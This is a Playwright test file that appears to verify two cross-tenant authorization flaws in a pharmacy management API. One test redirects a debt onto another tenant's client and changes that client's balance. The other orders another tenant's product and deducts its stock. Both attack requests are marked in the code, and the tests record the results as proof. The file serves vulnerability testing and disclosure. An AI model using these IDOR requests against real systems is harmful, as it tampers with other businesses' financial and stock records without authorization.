import { test, expect } from '@playwright/test'
import { mkdirSync, appendFileSync } from 'node:fs'
import path from 'node:path'
import { loginViaUI } from '../helpers/auth.js'
import { loadAccounts, apiRequest } from '../helpers/accounts.js'

const __cfg = loadAccounts()
const { accounts } = __cfg
const api = __cfg.backendApi
const proofs = path.join('e2e-reports', 'proofs')
mkdirSync(proofs, { recursive: true })
const record = (file, obj) => appendFileSync(path.join(proofs, file), JSON.stringify(obj) + '\n')
const stamp = Date.now().toString(36)

async function clientList(request, token) {
  const r = await apiRequest(request, 'GET', `${api}/clients`, { token })
  return r.status === 200 ? r.data : null
}
async function findClient(request, token, id) {
  const list = await clientList(request, token)
  return list?.find((c) => c.id === id) ?? null
}
async function productBatches(request, token, productId) {
  const r = await apiRequest(request, 'GET', `${api}/products/${productId}/batches`, { token })
  return r.status === 200 ? r.data : null
}
async function productQty(request, token, productId) {
  const r = await apiRequest(request, 'GET', `${api}/products/${productId}/batches`, { token })
  if (r.status !== 200) return null
  return r.data.reduce((s, b) => s + (b.quantity ?? 0), 0)
}

// Phase-0 claim A: DebtController::update reassigns a debt onto a client owned by
// ANOTHER tenant, mutating that tenant's client balance (cross-tenant write).
test('PHASE-0/A: debt update can be redirected onto another tenant client', async ({ request, page }, testInfo) => {
  const phA = accounts.pharmacyA
  const phB = accounts.pharmacyB

  const myB = await apiRequest(request, 'POST', `${api}/clients`, {
    token: phB.token, body: { name: `Victim Y ${stamp}`, phone: '07700001111' },
  })
  expect(myB.status).toBe(201)
  const victimId = (myB.data.id ?? myB.data.client_id).toString()

  const myX = await apiRequest(request, 'POST', `${api}/clients`, {
    token: phA.token, body: { name: `Attacker X ${stamp}`, phone: '07700002222' },
  })
  expect(myX.status).toBe(201)
  const attackerClientId = (myX.data.id ?? myX.data.client_id).toString()

  const yBefore = await findClient(request, phB.token, Number(victimId))
  expect(yBefore).not.toBeNull()

  const debt = await apiRequest(request, 'POST', `${api}/debts`, {
    token: phA.token, body: { client_id: attackerClientId, amount: 5000 },
  })
  expect(debt.status).toBe(201)
  const debtId = (debt.data.id ?? debt.data.debt?.id).toString()

  const aList = await clientList(request, phA.token)
  const yVisibleToAttacker = (aList ?? []).some((c) => c.id === Number(victimId))

  // ===== THE ATTACK =====
  const hijack = await apiRequest(request, 'PUT', `${api}/debts/${debtId}`, {
    token: phA.token, body: { client_id: victimId, amount: 5000 },
  })
  // =======================

  const yAfter = await findClient(request, phB.token, Number(victimId))
  const wroteForeignBalance = yAfter !== null &&
    Number(yAfter.current_debt) === (Number(yBefore.current_debt ?? 0) + 5000)

  record('phase0-debt-hijack.jsonl', {
    stamp, test: 'PHASE-0/A debt update cross-tenant client redirect',
    attackStatus: hijack.status,
    attackBody: JSON.stringify(hijack.data).slice(0, 260),
    attackerListShowsVictimClient: yVisibleToAttacker,
    debtId, victimId, attackerClientId,
    yBefore: { current_debt: yBefore.current_debt, balance_due: yBefore.balance_due },
    yAfter: yAfter ? { current_debt: yAfter.current_debt, balance_due: yAfter.balance_due } : null,
    foreignBalanceMutated: wroteForeignBalance,
  })

  await expect
    .poll(async () => {
      const c = await findClient(request, phB.token, Number(victimId))
      return c ? Number(c.current_debt) : null
    }, { timeout: 10_000 })
    .toBe(Number(yBefore.current_debt ?? 0) + 5000)

  // Visual proof: the victim tenant's debt page displays the tampered balance.
  try {
    await loginViaUI(page, phB.email, phB.password)
    await page.goto('/debt')
    await page.waitForLoadState('networkidle', { timeout: 30_000 }).catch(() => {})
    await page.screenshot({ path: path.join('e2e-reports', 'per-test', `phase0-A-victim-debt-after-hijack-${stamp}.png`), fullPage: true })
    record('phase0-debt-hijack.jsonl', { stamp, screenshot: true })
  } catch (e) {
    record('phase0-debt-hijack.jsonl', { stamp, screenshot: false, reason: String(e.message).slice(0, 200) })
  }
})

// Phase-0 claim B: OrderController::store deducts stock (InventoryBatch) of a product
// owned by ANOTHER tenant when the attacker references that product id in an order.
test('PHASE-0/B: order creation deducts another tenant stock', async ({ request }) => {
  const phA = accounts.pharmacyA
  const phB = accounts.pharmacyB
  const ds = accounts.drugStore

  const prod = await apiRequest(request, 'POST', `${api}/products`, {
    token: phB.token,
    body: { name: `Victim Prod ${stamp}`, scientific_name: `VP ${stamp}`, barcode: `VP${stamp}`, price: 800, quantity: 0, expiry_date: '2027-12-31' },
  })
  expect(prod.status).toBe(201)
  const victimProductId = (prod.data.id ?? prod.data.product?.id).toString()

  const batch = await apiRequest(request, 'POST', `${api}/products/${victimProductId}/batches`, {
    token: phB.token, body: { batch_number: `VB${stamp}`, quantity: 100, expiry_date: '2027-12-31' },
  })
  expect(batch.status).toBe(201)

  const before = await productQty(request, phB.token, Number(victimProductId))
  expect(before).toBe(100)

  // ===== THE ATTACK: tenant A orders 3 units of tenant B's product =====
  const order = await apiRequest(request, 'POST', `${api}/orders`, {
    token: phA.token,
    body: {
      supplier_id: ds.id, payment_method: 'cash', amount_paid: 800 * 3,
      items: [{ product_id: Number(victimProductId), quantity: 3 }],
    },
  })
  // ====================================================================

  const after = await productQty(request, phB.token, Number(victimProductId))
  const drained = before !== null && after !== null && before - after === 3

  record('phase0-order-stock-drain.jsonl', {
    stamp, test: 'PHASE-0/B order store cross-tenant stock deduction',
    orderStatus: order.status,
    orderBody: JSON.stringify(order.data).slice(0, 260),
    victimProductId,
    before, after, difference: before !== null && after !== null ? before - after : null,
    stockDeducted: drained,
  })

  expect(order.status).toBe(201)
  expect(drained).toBe(true)
  expect(after).toBe(before - 3)
})